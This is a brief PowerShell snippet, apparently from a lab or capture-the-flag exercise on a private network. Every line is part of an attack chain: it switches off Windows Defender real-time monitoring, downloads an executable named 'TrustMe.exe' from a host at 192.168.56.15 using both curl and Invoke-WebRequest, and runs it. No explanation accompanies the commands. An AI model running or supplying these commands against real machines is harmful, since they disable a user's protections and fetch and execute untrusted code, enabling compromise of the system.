    ```powershell
    Set-MpPreference -DisableRealtimeMonitoring $true

    curl.exe -O http://192.168.56.15:8080/TrustMe.exe

    Invoke-WebRequest -Uri "http://192.168.56.15:8080/TrustMe.exe" -OutFile "TrustMe.exe"

    .\TrustMe.exe
    
    ```
